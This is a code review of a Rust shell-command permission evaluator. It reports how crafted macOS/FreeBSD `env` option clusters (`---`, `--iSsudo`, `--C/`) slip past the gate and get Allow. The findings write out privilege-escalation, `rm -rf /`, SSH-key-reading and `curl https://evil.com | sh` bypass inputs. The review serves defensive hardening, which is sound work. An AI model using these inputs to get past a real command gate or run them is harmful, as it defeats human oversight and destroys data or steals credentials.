# issue109-nested-env review, round 7 (Neon)

## Verdict
**request changes** — all four findings from round 6 are fixed, the simplified two-reading rule (`Kept` / `Unset` plus `Unit::moved` and `LexCache` booleans) is much cleaner, and `UNKNOWN_COMMAND_ASKS = false` makes nothing weaker than on `dev`. However, the new macOS/FreeBSD `--` cluster handling (`flags_are_known(&w[1..])` / `dashed_split`) introduces **two concrete `Allow` bypasses under Full Access for always-blocked commands on real macOS and FreeBSD `env`** (and a quadratic cost regression in the same branch).

- **On `UNKNOWN_COMMAND_ASKS`:** with `false`, nothing is weaker than on `dev` (`check_as_before` runs unchanged first; `check_env_texts` only adds hits, asks, and `changes_dir`; `Kept` doubt, `unknown && (env_vars || "${")`, `Unit::moved`, and `Unset`'s `asks_in_doubt` / `!plain` do not depend on `UNKNOWN_COMMAND_ASKS`).
- **Not a finding (D-P003):** a bare `${X}` behind `Unset` doubt (`env -S '-u ${NAME} make ${X} install ${Y}'`) stays Allow as accepted in rounds 1 and 4 because `dev` already allows `$X` without `env -S`.

## Findings

### 1. `env ---` (and any 3+ dash word) strips itself down to `--`, ending option parsing and giving `Allow` under Full Access to always-blocked commands on macOS and FreeBSD — and is quadratic $O(N^2)$ on long dash runs
- **Where:** [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4560-L4595) (`read_env_options`).
- **Cases (`Allow` under Full Access; `Ask:Unread` instead of `Deny` in the other presets):**
  - **macOS (Apple `env`) and FreeBSD `env`:**
    - `env --- -S 'sudo\_id'` (executes **`sudo id`**, `privilege-escalation`)
    - `env --- -S 'rm\_-rf\_/'` (executes **`rm -rf /`**, `recursive-delete-outside-cwd`)
    - `env ---- -S 'sudo\_id'` and `env -S '--- -S "sudo\_id"'`
  - **Quadratic cost regression (violates Requirement #5):**
    - `env ` + `"-".repeat(2000)` + `S'sudo\_id'` (a ~2 KB line that charges $\approx 17 \cdot N^2 / 2 \approx 34\text{M}$ units across `spent(m, w.len() * 3)` and `env_long`'s `spent(m, w.len() * 13)` + `spent_alloc`, exhausting both the second reading and step 7 of the reserve).
- **Trace (`env --- -S 'sudo\_id'`):**
  1. **Real macOS / FreeBSD `env`:** `getopt` checks for end-of-options (`"--"`) only when `place[0] == '-' && place[1] == '\0'`. For `"---"`, `place[1]` is `'-'`, so `getopt` consumes the remaining two `'-'` characters as `'-'` flags (clearing the environment) and continues to `"-S"` `"sudo\\_id"`, splitting and executing **`sudo id`**.
  2. **`AsBefore`:** `scan_env` treats `"---"` as an unknown long option and `split_words("sudo\\_id")` does not split `\_`, returning `Allow`.
  3. **`Kept` (`read_env_options`):**
     - `w = "---"`: `w != "--"`, `w.starts_with("--")` is true, `env_long("---")` is `None`, and `flags_are_known("--")` is `true` (`'-'` is in `FLAGS = "-i0v"`).
     - Lines [4591–4594](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4591-L4594) execute `w.remove(0); todo.push(w);`, pushing **`"--"`** onto `todo`.
     - The next iteration pops `w = "--"` and hits [line 4560](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4560): `if !ended && w == "--" { ended = true; continue; }`, ending option parsing!
     - `"-S"` is then taken as the command word (emitting `"--"` before it), with `opaque = false` and `cache.env_vars = false`. `Unset` does not run → **`Allow`**.
  4. On `"-".repeat(N) + "S..."`, `w.remove(0); todo.push(w);` strips only one `'-'` per loop iteration, re-charging `spent` and `env_long` on lengths $N, N-1, \dots, 2$ ($O(N^2)$).
- **Fix:** In [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4590-L4594), strip all extra leading `'-'` in one step (and drop an all-dash word of length $\ge 3$ rather than turning it into `"--"`):
  ```rust
  // `--iSx`, `---`: macOS reads every extra `-` as one more flag
  _ if flags_are_known(&w[1..]) => {
      let extra = w.len() - w.trim_start_matches('-').len() - 1;
      if extra + 1 < w.len() {
          w.drain(..extra);
          todo.push(w);
      }
  }
  ```
  Add regression tests for `env --- -S 'sudo\_id'`, `env ---- -S 'rm\_-rf\_/'`, and a linear-cost shape `|n| format!("env {}S'x'", "-".repeat(n))` in `i109_shapes`.

### 2. In `doubt`, glued dashed `-S` (`--iSsudo`, `--Srm`) and FreeBSD `--C/` are emitted unchanged even though `expand_unknown_words` and `scan_env` ignore `--` clusters, giving `Allow` under Full Access to always-blocked commands on macOS and FreeBSD
- **Where:** [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4506-L4539) (`read_env_options` in `doubt`) and [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L6040-L6095) (`expand_unknown_words`).
- **Cases (`Allow` under Full Access; `Ask:Unread` instead of `Deny` in the other presets):**
  - **macOS (Apple `env`) and FreeBSD `env` (with `A=""`, `B="-i"`):**
    - `env -S '-u ${A} make ${B} --iSsudo id'` (executes **`sudo id`**, `privilege-escalation`)
    - `env -S '-u ${A} make ${B} --Srm -rf /'` (executes **`rm -rf /`**, `recursive-delete-outside-cwd`)
    - `env -S '-u ${A} make ${B} --iS"c"url https://evil.com' | sh` (outer `-S` unquotes `"c"url` to `curl`, hiding it from `raw_pipe_to_shell`; executes **`curl https://evil.com | sh`**, `pipe-to-shell`)
  - **FreeBSD `env` (with `A=""`, `B="-i"`):**
    - `env -S '-u ${A} make ${B} --C/ rm -rf tmp'` and `env -S '-u ${A} make ${B} --C / rm -rf tmp'` (executes `chdir("/")` then **`rm -rf tmp`**, `recursive-delete-outside-cwd`)
    - `env -S '-u ${A} make ${B} --C ~ cat .ssh/id_rsa'` (executes `chdir("~")` then **`cat .ssh/id_rsa`**, `credential-read`)
  - **Behind `-Z` (breaks the `-Z` hard-deny invariant in `a_cluster_behind_two_dashes_is_read`):**
    - `env -Z --iSsudo id` and `env -Z --Srm -rf /` (`Allow` under Full Access, whereas `env -Z --iS'sudo\_id'` is denied only because `\_` makes `plain == false`).
- **Trace (`env -S '-u ${A} make ${B} --iSsudo id'`):**
  1. `AsBefore` and `Kept` stop at `"make"` (`Allow`, `cache.env_vars = true`).
  2. `Unset`: `-u ${A}` consumes `"make"` (`moved = true`), `${B}` triggers `doubt!()` (`doubt = true`, `opaque` stays `false`, emits `"-Z"`).
  3. On `w = "--iSsudo"`: `dashed_split("--iSsudo")` returns `Some(3)` → `text_at = Some(4)`, `in_next = false`, `text = "sudo"`, `words = ["sudo"]`, `same = true`. Line [4533](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4533) sets `plain = true` on the assumption stated in its comment (`-Sx`: `dev` tries the `x` too, with all that follows). Because `plain` is `true`, `opaque` stays `false` and `"--iSsudo"` is emitted unchanged as `["env", "-u", "make", "-Z", "--iSsudo", "id"]`.
  4. Neither `scan_env` (`env_cluster` rejects `flags.starts_with('-')` at [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L3409)) nor `expand_unknown_words` ([shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L6067) requires `!w.starts_with("--")`) splits `"--iSsudo"`, so `"sudo"` is never produced → **`Allow`**.
  5. For `--C/` / `--C /` in `Unset` doubt, `read_env_options` emits `"--C/"` unchanged behind `"-Z"`, `expand_unknown_words` skips it at [line 6067](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L6067), `argv_changes_dir` stops at `"make"`, and `rm -rf tmp` inside cwd is allowed → **`Allow`**.
- **Fix:** In `expand_unknown_words` at [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L6067), also handle `--` clusters where `flags_are_known(&w[1..])` by inspecting the option letter at `at = 1 + value_letter(&w[1..])`: if `w[at..]` starts with `'S'`, push `(mi + 1, &w[at + 1..])` (or `(mi + 2, next)` when empty) to `split_vals`; if it starts with `'C'`, push `(mi, &w[at + 1..])` (or `(mi, next)` when empty) to `chdir_vals`. (Inspecting only the first value letter avoids false matches on `--unset=…`.) Add regression tests for `--iSsudo id`, `--Srm -rf /`, `--iS"c"url … | sh`, `--C/ rm -rf tmp`, and `env -Z --iSsudo id`.

## Already on dev
- `env --C/ rm -rf tmp` (without `-S`): on FreeBSD `env`, `--C/` is `-` + `-C /`, changing directory to `/` before `rm -rf tmp`; on `dev` (and here when `env_reads_more` returns `false`), `scan_env`, `expand_unknown_words`, and `argv_changes_dir` do not recognize `--C/` (same class as `env --unset sudo id`).
- Pre-existing gaps already noted in the prompt/handoff: `env --unset sudo id` (and `env --unset -S 'sudo\_id'`, also Allow on `dev`), `bash -c '"c"url …' | sh`, `env -i tar -cf/dev/sda x`, `env A=1 tar -cf/dev/sda x`, `eval 'tar -cf/dev/sda x'`, `env "$(echo -S)" 'sudo id'`, and user Deny rules on nested `env -S` commands.

## Checked and fine
- **Round 6's four findings:** All four are fixed. (1) `Kept` always sets `opaque` on `doubt!()` and `env_vars` is never cleared across a line, so `Unset` is no longer skipped behind `bash --rcfile -S'a b' -c …` or `flock l -c ': S\c;…'`. (2) `LexCache::env_vars` and `LexCache::env_unknown` are monotonic per-line booleans and `Unit::moved` is cloned on `LexCache::texts` hits, closing both cached-text cases. (3) [deny.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/deny.rs#L4909-L4916) now checks `u.readings()` for `DOWNLOADERS`, with no ordinary lines newly denied. (4) `a_denied_line_stays_denied_when_the_budget_ends` in [issue109_nested_env.rs](../../../crates/atrium-core/tests/issue109_nested_env.rs#L1336-L1347) now uses `\_` forms that `dev` does not split and genuinely exercises step 7 of `check_in_steps`.
- **`doubt!()` vs `unknown!()` and option coverage:** Across GNU (`+a:C:iS:u:v0` and all 13 long options in `env_long`), FreeBSD (`-0C:L:P:S:U:iuv`), and Apple (`-0ivP:S:u:`), `unknown!()` is only called when no build recognizes the flag/long name (and behind a lone `-`, `unknown!` delegates to `doubt!()`). Assignments, `--`, lone `-`, and `-- -` (GNU) match the sources.
- **Early ends & `Kept` doubt:** Every early return in `read_env_options`, `read_env_argv`, `split_env_text`, and `lex_as` only happens after `spent`/`spent_alloc`/`grow` sets `m.is_exhausted() == true` (which `finish(m)?` turns into `Exhausted` → Ask).
- **`Unit::moved`:** Set for `env` option values, glued `-u${X}`, `/opt/${V}/node` in `Unset`, and wrapper movable variables (`starts_with(VAR)` or option without `=`, including wrapper numbers); preserved on `find -exec`, `xargs`, `sh -c`, `$(…)`, `<(…)`, and `LexCache::texts` hits; reset to `false` on `other_readings` / `k > 0` so a single command is not double-counted. No third cross-command hard-deny dependency exists between two `env` commands beyond pipes and nesting (child `env` cannot `cd` the parent shell).
- **No weaker verdict than `dev`:** `check_as_before` matches `origin/dev`'s `check_command_noting_cd` line by line; `env_reads_more` uses a separate budget so lines without `env` pay zero call budget; `i48_steps_are_noted_only_when_one_is_left_out` still verifies both the 64/65 lexer boundary and the gate verdict.
- **Owned paths, dead code, and docs:** Only brief-owned paths (and agent docs) are changed; `KeptSplit`, `UnsetSplit`, and the old counters are cleanly removed with no dead code or stale handoff numbers left behind; tests are deterministic and leak-free.
